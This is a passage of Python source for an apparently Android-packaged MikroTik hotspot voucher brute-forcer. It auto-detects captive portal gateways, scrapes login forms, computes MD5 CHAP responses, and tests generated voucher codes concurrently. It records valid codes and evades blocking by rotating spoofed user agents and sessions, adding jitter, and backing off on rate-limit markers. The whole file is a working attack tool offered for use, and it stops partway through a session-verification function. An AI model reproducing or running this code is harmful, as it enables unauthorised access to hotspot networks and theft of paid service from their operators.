#!/usr/bin/env python3
"""
MG KHANT MIKROTIK SCANNER - Android APK UI (Kivy)
Matches the dark card layout from the uploaded screenshots:
- Header bar: MG KHANT MIKROTIK SCANNER
- Hero card: MG KHANT MIKROTIK SCANNER V14 + status subtitle
- Session card: Auto-detect URL input + DETECT SESSION button + status label
- Config card: Charset dropdown, LENGTH, PREFIX, THREADS, DELAY (ms),
  checkboxes (Auto-login & lock session / Background Run WakeLock ON),
  START SCAN (green) & STOP (red)
- Telemetry card: STATUS, TARGET, Tested | Limits | Errors, status line
- Session Engine card: VALID LIST / CLEAR (no hit list shown on screen by default)
"""
import asyncio
import threading
import time
from typing import Optional
from kivy.app import App
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.graphics import Color, Line, RoundedRectangle
from kivy.metrics import dp
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.checkbox import CheckBox
from kivy.uix.gridlayout import GridLayout
from kivy.uix.label import Label
from kivy.uix.popup import Popup
from kivy.uix.scrollview import ScrollView
from kivy.uix.spinner import Spinner
from kivy.uix.textinput import TextInput
# === EMBEDDED ENGINE ===
#!/usr/bin/env python3
"""
M121_fixed-v14.py - MGKHANT MIKROTIK SCANNER
Clean, auto-detecting MikroTik Hotspot Voucher Tool with:
- Brand banner: MGKHANT MIKROTIK SCANNER
- Auto-detection of Login URL, Logout URL, Success/Redirect URL, HTTP Method (GET/POST), and MD5 CHAP
- Clean, vertically aligned dashboard with real-time telemetry counters
- Streamlined step-by-step setup flow in English (no manual URL/extra clutter prompts needed)
"""

import os
import sys
import asyncio
import aiohttp
import hashlib
import time
import re
import random
import string
import shutil
import subprocess
from urllib.parse import urlparse, urljoin
from typing import Optional, Tuple, Set, List, Dict
from enum import Enum
from datetime import datetime
import logging

try:
    from PIL import Image
except Exception:
    Image = None

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    handlers=[logging.FileHandler("scanner.log", encoding="utf-8")],
)
logger = logging.getLogger("MGKHANT_SCANNER")

# ==================== COLORS ====================
GREEN = "\033[1;32m"
RED = "\033[1;31m"
YELLOW = "\033[1;33m"
BLUE = "\033[1;34m"
CYAN = "\033[1;36m"
MAGENTA = "\033[1;35m"
WHITE = "\033[1;37m"
BOLD = "\033[1m"
RESET = "\033[0m"
EMBLEM_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "neon_dollar_emblem.png")


class CheckResult(Enum):
    FOUND = "found"
    BUSY = "busy"
    EXPIRED = "expired"
    INVALID = "invalid"


def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')


def print_emblem(max_width=40):
    if Image is None or not os.path.exists(EMBLEM_FILE):
        return
    try:
        image = Image.open(EMBLEM_FILE).convert("RGB")
        width = min(max_width, 40)
        height = max(2, int(image.height * width / image.width / 2))
        image = image.resize((width, height))
        pixels = image.load()
        lines = []
        for y in range(0, height, 2):
            line = []
            for x in range(width):
                top = pixels[x, y]
                bottom = pixels[x, min(y + 1, height - 1)]
                line.append(
                    f"\033[38;2;{top[0]};{top[1]};{top[2]}m"
                    f"\033[48;2;{bottom[0]};{bottom[1]};{bottom[2]}m▀"
                )
            lines.append("".join(line) + RESET)
        print("\n".join(lines))
    except Exception:
        pass


def show_banner():
    clear_screen()
    print_emblem()
    print(f"{BOLD}{CYAN}MGKHANT MIKROTIK SCANNER{RESET} {WHITE}// {GREEN}LIVE CAPTIVE VOUCHER ENGINE{RESET}")
    print(f"{WHITE}----------------------------------------------------------------{RESET}")


# ==================== CONFIG ====================
class Config:
    TIMEOUT = 10
    CONNECT_TIMEOUT = 6
    DELAY_NORMAL = 0.35
    JITTER_MIN = 0.25
    JITTER_MAX = 0.85
    COOLDOWN_ON_BLOCK = 25.0
    SESSION_ROTATE_EVERY = 20

    # Auto-detected per router/gateway at runtime
    LOGIN_URL = ""
    SUCCESS_URL = ""
    LOGOUT_URL = ""
    PROBE_URLS = [
        "http://192.168.88.1/login",
        "http://192.168.1.1/login",
        "http://10.5.50.1/login",
        "http://10.0.0.1/login",
        "http://mexon.net/login",
        "http://neverssl.com/",
        "http://detectportal.firefox.com/success.txt",
    ]

    # 1: Number
    # 2: English (UPPERCASE)
    # 3: english (lowercase)
    # 4: Mixed (UPPERCASE)
    # 5: mixed (lowercase)
    CHAR_TYPE_MODE = 1

    VOUCHER_LENGTH = 6
    VOUCHER_MIN = 100000
    VOUCHER_MAX = 999999

    # 1: random, 2: sequential
    SCAN_ORDER_MODE = 1
    PREFIX = ""
    MAX_ATTEMPTS = 0

    TESTED_FILE = "tested.txt"
    FOUND_FILE = "found.txt"

    SEMAPHORE_LIMIT = 3
    BATCH_SIZE = 3
    CONTINUE_AFTER_HIT = True

    # Auto MikroTik Settings
    AUTH_METHOD = "AUTO"       # Auto-detected GET/POST
    PASSWORD_MODE = 1          # 1: Blank (""), 2: Same as Voucher, 3: Custom Fixed Password
    CUSTOM_PASSWORD = ""
    USE_CHAP = True            # Auto-detect & compute MD5 CHAP if router requires it


# ==================== MIKROTIK CHAP HELPER ====================
def decode_mikrotik_escapes(escaped_str: str) -> bytes:
    result = bytearray()
    i = 0
    n = len(escaped_str)
    while i < n:
        if escaped_str[i] == '\\' and i + 1 < n:
            if i + 3 < n and all(c in '01234567' for c in escaped_str[i+1:i+4]):
                val = int(escaped_str[i+1:i+4], 8)
                result.append(val & 0xFF)
                i += 4
                continue
            elif escaped_str[i+1] == 'x' and i + 3 < n and all(c in '0123456789abcdefABCDEF' for c in escaped_str[i+2:i+4]):
                val = int(escaped_str[i+2:i+4], 16)
                result.append(val & 0xFF)
                i += 4
                continue
        result.append(ord(escaped_str[i]) & 0xFF)
        i += 1
    return bytes(result)


def compute_chap_md5(chap_id_raw: str, password: str, chap_challenge_raw: str) -> str:
    id_bytes = decode_mikrotik_escapes(chap_id_raw)
    chal_bytes = decode_mikrotik_escapes(chap_challenge_raw)
    pwd_bytes = password.encode('utf-8', errors='ignore')
    payload = id_bytes + pwd_bytes + chal_bytes
    return hashlib.md5(payload).hexdigest()


# ==================== FILE OPS ====================
def _resolve_storage_path(filename: str) -> str:
    try:
        app = App.get_running_app()
        if app and getattr(app, "user_data_dir", None):
            os.makedirs(app.user_data_dir, exist_ok=True)
            return os.path.join(app.user_data_dir, filename)
    except Exception:
        pass
    return filename

def get_timestamp():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def load_found_entries() -> List[Tuple[str, str, str]]:
    entries: List[Tuple[str, str, str]] = []
    try:
        if os.path.exists(_resolve_storage_path(Config.FOUND_FILE)):
            with open(_resolve_storage_path(Config.FOUND_FILE), "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    m = re.search(r"\[([^\]]+)\]\s+(\S+)\s+→\s*(.*)", line)
                    if m:
                        entries.append((m.group(2).strip(), m.group(1).strip(), m.group(3).strip()))
    except Exception:
        pass
    return entries


def save_found(voucher: str, redirect_url: str = ""):
    ts = get_timestamp()
    existing = {code for code, _, _ in load_found_entries()}
    if voucher in existing:
        return
    target_url = redirect_url if redirect_url else Config.SUCCESS_URL
    with open(_resolve_storage_path(Config.FOUND_FILE), "a", encoding="utf-8") as f:
        f.write(f"[{ts}] {voucher} → {target_url}\n")


def save_tested(voucher: str):
    with open(_resolve_storage_path(Config.TESTED_FILE), "a", encoding="utf-8") as f:
        f.write(f"{voucher}\n")


def load_tested() -> Set[str]:
    try:
        if os.path.exists(_resolve_storage_path(Config.TESTED_FILE)):
            with open(_resolve_storage_path(Config.TESTED_FILE), "r", encoding="utf-8", errors="ignore") as f:
                return set(line.strip() for line in f if line.strip())
    except Exception:
        pass
    return set()


# ==================== VOUCHER GENERATOR & VALIDATOR ====================
def _get_charset_for_mode(mode: int) -> str:
    if mode == 1:
        return string.digits
    elif mode == 2:
        return string.ascii_uppercase
    elif mode == 3:
        return string.ascii_lowercase
    elif mode == 4:
        return string.digits + string.ascii_uppercase
    else:
        return string.digits + string.ascii_lowercase


def is_valid_prefix(prefix: str) -> bool:
    if not prefix:
        return True
    if len(prefix) >= Config.VOUCHER_LENGTH:
        return False
    mode = Config.CHAR_TYPE_MODE
    if mode == 1:
        return prefix.isdigit()
    elif mode == 2:
        return prefix.isalpha() and prefix.isupper()
    elif mode == 3:
        return prefix.isalpha() and prefix.islower()
    elif mode == 4:
        return prefix.isalnum() and not any(c.islower() for c in prefix)
    else:
        return prefix.isalnum() and not any(c.isupper() for c in prefix)


def is_valid_voucher_format(voucher: str) -> bool:
    if len(voucher) != Config.VOUCHER_LENGTH:
        return False
    mode = Config.CHAR_TYPE_MODE
    if mode == 1:
        return voucher.isdigit()
    elif mode == 2:
        return voucher.isalpha() and voucher.isupper()
    elif mode == 3:
        return voucher.isalpha() and voucher.islower()
    elif mode == 4:
        return voucher.isalnum() and not any(c.islower() for c in voucher)
    else:
        return voucher.isalnum() and not any(c.isupper() for c in voucher)


def generate_voucher(prefix: str = "") -> str:
    remaining_length = Config.VOUCHER_LENGTH - len(prefix)
    if remaining_length <= 0:
        return prefix[:Config.VOUCHER_LENGTH]
    chars = _get_charset_for_mode(Config.CHAR_TYPE_MODE)
    suffix = ''.join(random.choices(chars, k=remaining_length))
    return prefix + suffix


def compute_prefix_bounds(prefix: str, length: int) -> Tuple[int, int]:
    if prefix and prefix.isdigit() and len(prefix) < length:
        rem = length - len(prefix)
        start_num = int(prefix + ("0" * rem))
        end_num = int(prefix + ("9" * rem))
        return start_num, end_num
    default_min = 10 ** (length - 1)
    default_max = (10 ** length) - 1
    return default_min, default_max


# ==================== TTS ALERT HELPER ====================
class TTSAlert:
    def __init__(self):
        self._stop = False
        self._task: Optional[asyncio.Task] = None
        self.active = False

    async def _speak_loop(self, voucher: str):
        has_tts = shutil.which("termux-tts-speak") is not None
        while not self._stop:
            if has_tts:
                try:
                    proc = await asyncio.create_subprocess_exec(
                        "termux-tts-speak",
                        f"Valid voucher found. {voucher}",
                        stdout=asyncio.subprocess.DEVNULL,
                        stderr=asyncio.subprocess.DEVNULL
                    )
                    await proc.wait()
                except Exception:
                    pass
            else:
                sys.stdout.write("\a")
                sys.stdout.flush()
            await asyncio.sleep(2.5)

    async def _wait_enter(self):
        loop = asyncio.get_running_loop()
        try:
            await loop.run_in_executor(None, sys.stdin.readline)
            self._stop = True
            self.active = False
        except Exception:
            pass

    def start(self, voucher: str):
        self._stop = False
        self.active = True
        self._task = asyncio.create_task(self._speak_loop(voucher))
        asyncio.create_task(self._wait_enter())

    def stop(self):
        self._stop = True
        self.active = False
        if self._task and not self._task.done():
            self._task.cancel()



# ==================== APK UI / CONTROL STATE ====================
class ApkControlState:
    def __init__(self):
        self.running = False
        self.stop_requested = False
        self.state_label = "IDLE"
        self.gateway_detected = "AUTO-SCANNING"
        self.session_status = "DISCONNECTED"
        self.last_action = "READY"
        self.tested_count = 0
        self.rate_per_min = 0
        self.progress_pct = 0.0
        self.busy_count = 0
        self.expired_count = 0
        self.invalid_count = 0
        self.current_code = "------"
        self.endpoint = ""
        self.status_msg = "Press [1] Start Scanner or [2] Stop Scanner"

    def set_running(self):
        self.running = True
        self.stop_requested = False
        self.state_label = "RUNNING"
        self.last_action = "START SCANNER"

    def request_stop(self):
        self.stop_requested = True
        self.running = False
        self.state_label = "STOPPING"
        self.last_action = "STOP SCANNER"

    def set_stopped(self, status_msg: str = "Scanner stopped"):
        self.running = False
        self.state_label = "STOPPED"
        self.status_msg = status_msg

    def set_online(self, endpoint: str = ""):
        self.running = False
        self.state_label = "ONLINE"
        self.session_status = "CONNECTED"
        if endpoint:
            self.endpoint = endpoint
        self.status_msg = "Session locked & internet active"

# ==================== MAIN TOOL ====================
class VoucherTool:
    def __init__(self):
        self.debug = False
        self._session: Optional[aiohttp.ClientSession] = None
        self._connector: Optional[aiohttp.TCPConnector] = None
        self._stop_scan = False
        self._pause_scan = False
        self._hits_list: List[Tuple[str, str, str]] = []
        self._last_hit: Optional[Tuple[str, str, str]] = None
        self._status_msgs: List[str] = []
        self._tts = TTSAlert()
        self._detected_method = "POST"
        self._detected_chap = True
        self._chap_changes_per_get = True
        self._cookies_present = False
        self._cached_chap: Optional[Tuple[str, str]] = None
        self._gateway_locked = False
        self._gateway_origin = ""
        self._user_field = "username"
        self._pass_field = "password"
        self._extra_fields: Dict[str, str] = {}
        self._req_counter = 0
        self._counter_lock = asyncio.Lock()
        self._tested_lock = asyncio.Lock()
        self._found_lock = asyncio.Lock()
        self._tested_buffer: List[str] = []
        self._delay_multiplier = 1.0
        self._consecutive_blocks = 0
        self._max_block_streak = 4
        self.apk_ui = ApkControlState()
        self._user_agents = [
            "Mozilla/5.0 (Linux; Android 15; Redmi Note 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 14; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        ]

    async def rotate_session(self):
        if self._session and not self._session.closed:
            try:
                await self._session.close()
            except Exception:
                pass
        if self._connector:
            try:
                await self._connector.close()
            except Exception:
                pass
        self._session = None
        self._connector = None
        self._cached_chap = None

    async def get_session(self) -> aiohttp.ClientSession:
        if self._session is None or self._session.closed:
            self._connector = aiohttp.TCPConnector(
                limit=max(16, Config.SEMAPHORE_LIMIT * 2),
                ttl_dns_cache=300,
                enable_cleanup_closed=True
            )
            timeout = aiohttp.ClientTimeout(total=Config.TIMEOUT, connect=Config.CONNECT_TIMEOUT)
            self._session = aiohttp.ClientSession(connector=self._connector, cookie_jar=aiohttp.CookieJar(), timeout=timeout)
        return self._session


    def start_scanner(self):
        self._stop_scan = False
        self._pause_scan = False
        self.apk_ui.set_running()

    def stop_scanner(self):
        self._stop_scan = True
        self._pause_scan = False
        self._tts.stop()
        self.apk_ui.request_stop()

    async def close_session(self):
        self._tts.stop()
        if self._session and not self._session.closed:
            await self._session.close()
        if self._connector:
            await self._connector.close()

    async def save_tested_async(self, voucher: str):
        async with self._tested_lock:
            self._tested_buffer.append(voucher)
            if len(self._tested_buffer) >= 20:
                await self._flush_tested_locked()

    async def _flush_tested_locked(self):
        if not self._tested_buffer:
            return
        try:
            with open(_resolve_storage_path(Config.TESTED_FILE), "a", encoding="utf-8") as f:
                f.write("\n".join(self._tested_buffer) + "\n")
            self._tested_buffer.clear()
        except Exception as e:
            logger.error(f"Failed to flush tested buffer: {e}")

    async def flush_tested(self):
        async with self._tested_lock:
            await self._flush_tested_locked()

    async def save_found_async(self, voucher: str, redirect_url: str = ""):
        async with self._found_lock:
            save_found(voucher, redirect_url)

    def _derive_gateway_urls(self, resolved_login_url: str, action_url: Optional[str] = None, html: str = ""):
        if action_url:
            full_login = urljoin(resolved_login_url, action_url)
        else:
            full_login = resolved_login_url

        parsed = urlparse(full_login)
        if parsed.scheme and parsed.netloc:
            base = f"{parsed.scheme}://{parsed.netloc}"
            self._gateway_origin = base
            Config.LOGIN_URL = full_login

            status_url = f"{base}/status"
            logout_url = f"{base}/logout"

            if html:
                for name_pat in [
                    r'name=["\']?(?:dst|link-status|popup|url|redirect)["\']?[^>]*value=["\']([^"\']+)["\']',
                    r'value=["\']([^"\']+)["\'][^>]*name=["\']?(?:dst|link-status|popup|url|redirect)["\']?'
                ]:
                    m_st = re.search(name_pat, html, re.I)
                    if m_st and m_st.group(1).strip():
                        cand_st = urljoin(full_login, m_st.group(1).strip())
                        if "/status" in cand_st.lower() or cand_st.startswith("http"):
                            status_url = cand_st
                            break

                for lo_pat in [
                    r'href=["\']([^"\']*logout[^"\']*)["\']',
                    r'action=["\']([^"\']*logout[^"\']*)["\']',
                    r'["\'](/[^"\']*logout[^"\']*)["\']'
                ]:
                    m_lo = re.search(lo_pat, html, re.I)
                    if m_lo and m_lo.group(1).strip():
                        logout_url = urljoin(full_login, m_lo.group(1).strip())
                        break

            Config.SUCCESS_URL = status_url
            Config.LOGOUT_URL = logout_url

        # Extract hidden/text input field names if present
        user_field = "username"
        pass_field = "password"
        extra_fields: Dict[str, str] = {}
        if html:
            inputs = re.findall(r'<input[^>]+>', html, re.I)
            for tag in inputs:
                nm = re.search(r'name=["\']([^"\']+)["\']', tag, re.I)
                if not nm:
                    continue
                fname = nm.group(1).strip()
                fl = fname.lower()
                val_m = re.search(r'value=["\']([^"\']*)["\']', tag, re.I)
                fval = val_m.group(1) if val_m else ""
                type_m = re.search(r'type=["\']([^"\']+)["\']', tag, re.I)
                ftype = (type_m.group(1) if type_m else "").lower()

                if ftype == "password" or fl in ("password", "pass", "pin", "secret"):
                    pass_field = fname
                elif fl in ("username", "user", "voucher", "code", "token", "login", "id"):
                    user_field = fname
                elif ftype == "hidden" and fl not in ("chap-id", "chap-challenge"):
                    extra_fields[fname] = fval

        self._user_field = user_field
        self._pass_field = pass_field
        self._extra_fields = extra_fields

    async def _discover_subnet_gateways(self) -> List[str]:
        candidates: List[str] = []
        seen = set()

        def add_cand(u: str):
            if u and u not in seen:
                seen.add(u)
                candidates.append(u)

        for u in Config.PROBE_URLS:
            add_cand(u)

        common_hosts = [
            "192.168.88.1", "192.168.1.1", "192.168.0.1", "192.168.2.1",
            "192.168.10.1", "192.168.20.1", "192.168.30.1", "192.168.50.1",
            "192.168.100.1", "192.168.188.1", "10.5.50.1", "10.0.0.1",
            "10.10.10.1", "172.16.0.1", "172.16.1.1"
        ]
        for host in common_hosts:
            add_cand(f"http://{host}/login")
            add_cand(f"http://{host}/")
            add_cand(f"http://{host}/status")

        return candidates

    def _get_default_gateway_ip(self) -> Optional[str]:
        try:
            if os.path.exists("/proc/net/route"):
                with open("/proc/net/route", "r", encoding="utf-8", errors="ignore") as f:
                    for line in f.readlines()[1:]:
                        parts = line.strip().split()
                        if len(parts) >= 3 and parts[1] == "00000000":
                            hex_ip = parts[2]
                            if len(hex_ip) == 8:
                                octets = [str(int(hex_ip[i:i+2], 16)) for i in (6, 4, 2, 0)]
                                gw = ".".join(octets)
                                if gw != "0.0.0.0":
                                    return gw
        except Exception:
            pass
        # Fallback: inspect /proc/net/arp for local router candidate
        try:
            if os.path.exists("/proc/net/arp"):
                with open("/proc/net/arp", "r", encoding="utf-8", errors="ignore") as f:
                    for line in f.readlines()[1:]:
                        parts = line.strip().split()
                        if len(parts) >= 4 and parts[2] != "0x0":
                            ip = parts[0]
                            if ip.endswith(".1") or ip.endswith(".254"):
                                return ip
        except Exception:
            pass
        return None

    @staticmethod
    def _score_hotspot_html(url: str, html: str, status: int) -> int:
        low = (html or "").lower()
        u_low = (url or "").lower()
        score = 0
        if "chap-id" in low or "chap-challenge" in low or "hexmd5" in low:
            score += 60
        if "mikrotik" in low or "hotspot" in low:
            score += 35
        if "<form" in low and ("username" in low or "password" in low or "voucher" in low):
            score += 40
        if "login" in u_low or "captive" in u_low or "portal" in u_low:
            score += 15
        if status in (301, 302, 307, 308, 401, 503):
            score += 10
        if status == 204 or low.strip() in ("", "success", "success text"):
            score -= 50
        return score

    async def auto_detect_hotspot(self) -> bool:
        session = await self.get_session()
        gw_ip = self._get_default_gateway_ip()
        priority_probes: List[str] = []
        if gw_ip:
            for port_prefix in ("", ":8080", ":8888"):
                host_base = f"http://{gw_ip}{port_prefix}"
                priority_probes.extend([
                    f"{host_base}/login",
                    f"{host_base}/",
                    f"{host_base}/status",
                ])

        portal_probes = priority_probes + [
            "http://detectportal.firefox.com/success.txt",
            "http://neverssl.com/",
            "http://connectivitycheck.gstatic.com/generate_204",
            "http://captive.apple.com/hotspot-detect.html",
        ]

        best_candidate: Optional[Tuple[int, str, Optional[str], str]] = None

        async def _probe_scored(cand_url: str, timeout_s: float = 3.5) -> Optional[Tuple[int, str, Optional[str], str]]:
            try:
                async with session.get(cand_url, timeout=timeout_s, allow_redirects=True, ssl=False) as resp:
                    if resp.status not in (200, 204, 301, 302, 307, 308, 401, 503):
                        return None
                    final_url = str(resp.url)
                    html = await resp.text(errors="ignore")
                    score = self._score_hotspot_html(final_url, html, resp.status)
                    if score < 25:
                        return None
                    action_m = re.search(r'<form[^>]*action=["\']?([^"\'\s>]+)["\']?', html, re.I)
                    action_val = action_m.group(1) if action_m else None
                    return (score, final_url, action_val, html)
            except Exception:
                return None

        for p_url in portal_probes:
            res = await _probe_scored(p_url, timeout_s=4.0)
            if res:
                if best_candidate is None or res[0] > best_candidate[0]:
                    best_candidate = res
                if res[0] >= 90:
                    break

        if best_candidate is None or best_candidate[0] < 60:
            all_candidates = await self._discover_subnet_gateways()
            for i in range(0, len(all_candidates), 8):
                chunk = all_candidates[i:i + 8]
                results = await asyncio.gather(*(_probe_scored(u, timeout_s=2.5) for u in chunk), return_exceptions=True)
                for item in results:
                    if isinstance(item, tuple) and item[1]:
                        if best_candidate is None or item[0] > best_candidate[0]:
                            best_candidate = item

        if best_candidate is not None:
            _, final_url, action_val, html = best_candidate
            self._derive_gateway_urls(final_url, action_val, html)
            self._gateway_locked = True
            method, chap_id, _ = await self.inspect_login_page(allow_url_update=False)
            self._detected_method = method
            self._detected_chap = bool(chap_id) and Config.USE_CHAP
            return True

        self._derive_gateway_urls(Config.LOGIN_URL)
        self._gateway_locked = True
        method, chap_id, _ = await self.inspect_login_page(allow_url_update=False)
        self._detected_method = method
        self._detected_chap = bool(chap_id) and Config.USE_CHAP
        return False

    async def inspect_login_page(self, allow_url_update: bool = True) -> Tuple[str, Optional[str], Optional[str]]:
        try:
            session = await self.get_session()
            async with session.get(Config.LOGIN_URL, allow_redirects=True) as resp:
                html = await resp.text(errors="ignore")
                low = html.lower()

                action_m = re.search(r'<form[^>]*action=["\']?([^"\'\s>]+)["\']?', html, re.I)
                if allow_url_update and not self._gateway_locked:
                    if action_m and action_m.group(1).strip():
                        resolved_action = urljoin(str(resp.url), action_m.group(1).strip())
                        if resolved_action and resolved_action != Config.LOGIN_URL:
                            Config.LOGIN_URL = resolved_action
                    self._derive_gateway_urls(str(resp.url), action_m.group(1) if action_m else None, html)

                method = "POST"
                form_match = re.search(r'<form[^>]*method=["\']?(get|post)["\']?', low)
                if form_match:
                    method = form_match.group(1).upper()
                elif "chap-id" in low or "chap-challenge" in low:
                    method = "POST"

                chap_id = None
                chap_challenge = None
                chap_match = re.search(
                    r"hexMD5\(\s*['\"]([^'\"]+)['\"]\s*\+\s*[^+]+\+\s*['\"]([^'\"]+)['\"]\s*\)",
                    html
                )
                if chap_match:
                    chap_id = chap_match.group(1)
                    chap_challenge = chap_match.group(2)
                else:
                    id_m = re.search(r'name=["\']chap-id["\'][^>]*value=["\']([^"\']*)["\']', html, re.I)
                    ch_m = re.search(r'name=["\']chap-challenge["\'][^>]*value=["\']([^"\']*)["\']', html, re.I)
                    if id_m and ch_m and id_m.group(1) and ch_m.group(1):
                        chap_id = id_m.group(1)
                        chap_challenge = ch_m.group(1)

                return method, chap_id, chap_challenge
        except Exception:
            return "POST", None, None

    async def check_host(self, url: str) -> bool:
        try:
            session = await self.get_session()
            async with session.get(url, allow_redirects=True) as resp:
                return resp.status in (200, 301, 302, 307, 308)
        except Exception:
            return False

    async def wait_for_host(self, url: str) -> bool:
        attempt = 0
        while not self._stop_scan:
            attempt += 1
            if await self.check_host(url):
                return True
            print(f"\r{YELLOW}[!] Waiting for MikroTik host — retry #{attempt} (5s)...{RESET}", end="", flush=True)
            await asyncio.sleep(5)
        return False

    async def is_internet_online(self) -> bool:
        try:
            session = await self.get_session()
            async with session.get("http://connectivitycheck.gstatic.com/generate_204", timeout=4, allow_redirects=False) as resp:
                return resp.status == 204
        except Exception:
            return False

    async def hard_pre_scan_check(self) -> bool:
        print(f"\n{CYAN}[*] Auto-detecting MikroTik & connection state...{RESET}")
        if await self.is_internet_online():
            print(f"{YELLOW}[!] Active session detected — auto logging out...{RESET}")
            await self.perform_logout()
            if await self.is_internet_online():
                print(f"{RED}[!] Session still active. Please disconnect and retry.{RESET}")
                return False

        self._gateway_locked = False
        self._cached_chap = None
        self._extra_fields = {}
        detected = await self.auto_detect_hotspot()
        if not detected:
            gw_ip = self._get_default_gateway_ip()
            candidates = []
            if gw_ip:
                for p in ("", ":8080", ":8888"):
                    candidates.append(f"http://{gw_ip}{p}/login")
                    candidates.append(f"http://{gw_ip}{p}/")
            candidates.extend(["http://192.168.88.1/login", "http://192.168.1.1/login", "http://10.5.50.1/login"])
            session = await self.get_session()
            found_any = False
            for cand in candidates:
                try:
                    async with session.get(cand, timeout=3.5, allow_redirects=True, ssl=False) as resp:
                        html = await resp.text(errors="ignore")
                        if self._score_hotspot_html(str(resp.url), html, resp.status) >= 25:
                            action_m = re.search(r'<form[^>]*action=["\']?([^"\'\s>]+)["\']?', html, re.I)
                            self._derive_gateway_urls(str(resp.url), action_m.group(1) if action_m else None, html)
                            found_any = True
                            break
                except Exception:
                    continue
            if not found_any:
                base = f"http://{gw_ip}" if gw_ip else "http://192.168.88.1"
                self._derive_gateway_urls(f"{base}/login")
            self._gateway_locked = True
            method, chap_id, chap_ch = await self.inspect_login_page(allow_url_update=True)
            self._detected_method = method
            self._detected_chap = bool(chap_id) and Config.USE_CHAP
            if chap_id and chap_ch:
                self._cached_chap = (chap_id, chap_ch)

        # Re-check CHAP consistency across two GETs so routers with static/rotating CHAP work reliably
        if self._detected_chap and Config.LOGIN_URL:
            session = await self.get_session()
            hdrs = {
                "User-Agent": random.choice(self._user_agents),
                "Referer": Config.LOGIN_URL,
                "Origin": self._gateway_origin,
            }
            c1 = await self._fetch_session_chap(session, Config.LOGIN_URL, hdrs)
            c2 = await self._fetch_session_chap(session, Config.LOGIN_URL, hdrs)
            if c1[0] and c2[0]:
                self._chap_changes_per_get = (c1 != c2)
                self._cached_chap = c2

        flow = await self.probe_post_session_flow()
        logger.info(f"Session flow probe: {flow}")
        print(
            f"{GREEN}[OK] Target: {Config.LOGIN_URL} | Method: {self._detected_method} | "
            f"CHAP: {'ON' if self._detected_chap else 'OFF'}{RESET}"
        )
        return True

    async def perform_logout(self):
        session = await self.get_session()
        logout_urls = [u for u in (Config.LOGOUT_URL, f"{self._gateway_origin}/logout" if self._gateway_origin else "") if u]
        seen = set()
        for url in logout_urls:
            if url in seen:
                continue
            seen.add(url)
            try:
                async with session.get(url, timeout=4, allow_redirects=True) as _:
                    pass
            except Exception:
                pass
        await asyncio.sleep(0.8)

    def _password_candidates(self, voucher: str) -> List[str]:
        primary = self._get_password_for_voucher(voucher)
        if Config.PASSWORD_MODE == 1:
            return [primary, voucher]
        return [primary]

    def _get_password_for_voucher(self, voucher: str) -> str:
        if Config.PASSWORD_MODE == 1:
            return ""
        elif Config.PASSWORD_MODE == 2:
            return voucher
        else:
            return Config.CUSTOM_PASSWORD

    def _is_success_response(self, status: int, location: str, html_low: str) -> bool:
        # Reject any error, expired, busy, login form, logout, or CHAP template response immediately
        hard_fail_markers = [
            "invalid username or password",
            "invalid password",
            "invalid user",
            "user not found",
            "unknown user",
            "authentication failed",
            "radius timeout",
            "no more sessions",
            "simultaneous session",
            "already logged in",
            "expired",
            "credit limit",
            "uptime limit",
            "traffic limit",
            "login failed",
            "error",
            "logout",
            "/logout",
            "action=logout",
            "mikrotik hotspot > login",
            "$(chap-id)",
            "$(chap-challenge)",
            'name="username"',
            'name="password"',
            'type="password"',
            "type='password'"
        ]

        if html_low and any(fail in html_low for fail in hard_fail_markers):
            return False

        # 1. Redirect check: must redirect to status page or external destination without login/error/logout
        if status in (301, 302, 307, 308) and location:
            loc_low = location.lower().strip()
            if any(bad in loc_low for bad in ["login", "error", "logout", "chap-id", "username="]):
                return False
            success_base = Config.SUCCESS_URL.lower().rstrip("/")
            if success_base and (
                loc_low == success_base
                or loc_low.startswith(success_base + "?")
                or loc_low.startswith(success_base + "/")
                or "/status" in loc_low
            ):
                return True
            # Do NOT treat arbitrary external redirects as a guaranteed hit without verification
            return False

        # 2. HTTP 200 status page check: must explicitly show logged-in status without login form
        if status == 200 and html_low:
            has_login_form = ("<form" in html_low and ("username" in html_low or "password" in html_low))
            if has_login_form:
                return False

            strong_status_markers = [
                "mikrotik hotspot > status",
                "you are logged in",
                "logged in as",
                "session time left",
                "bytes in / out",
                "ip address:",
                "mac address:"
            ]
            if any(marker in html_low for marker in strong_status_markers):
                return True

        return False

    def _is_ip_blocked_response(self, status: int, html_low: str) -> bool:
        if status in (403, 408, 429, 502, 503, 504):
            return True
        if html_low and any(b in html_low for b in [
            "too many requests",
            "rate limit",
            "temporarily banned",
            "ip blocked",
            "access denied",
            "try again later",
            "flood",
            "firewall",
            "blacklist",
            "blocked",
            "captcha",
        ]):
            return True
        return False

    async def _verify_usable_session(self, redirect_url: str) -> bool:
        session = await self.get_session()
        probes = [
            "http://detectportal.firefox.com/success.txt",
            "http://connectivitycheck.gstatic.com/generate_204",
        ]
        for probe in probes:
            try:
                async with session.get(probe, timeout=4, allow_redirects=False) as g_resp:
                    loc = (g_resp.headers.get("Location") or "").lower()
                    if g_resp.status == 204:
                        return True
                    if probe.endswith("success.txt") and g_resp.status == 200:
                        txt = (await g_resp.text(errors="ignore")).strip().lower()
                        if "success" in txt and (not self._gateway_origin or urlparse(self._gateway_origin).netloc.lower() not in txt):
                            return True
                    if self._gateway_origin and urlparse(self._gateway_origin).netloc.lower() in loc:
                        continue
            except Exception:
                continue

        # Fallback for networks that block generate_204: require confirmed status page without login/error/logout
        check_targets: List[str] = []
        if redirect_url and redirect_url.startswith("http"):
            check_targets.append(redirect_url)
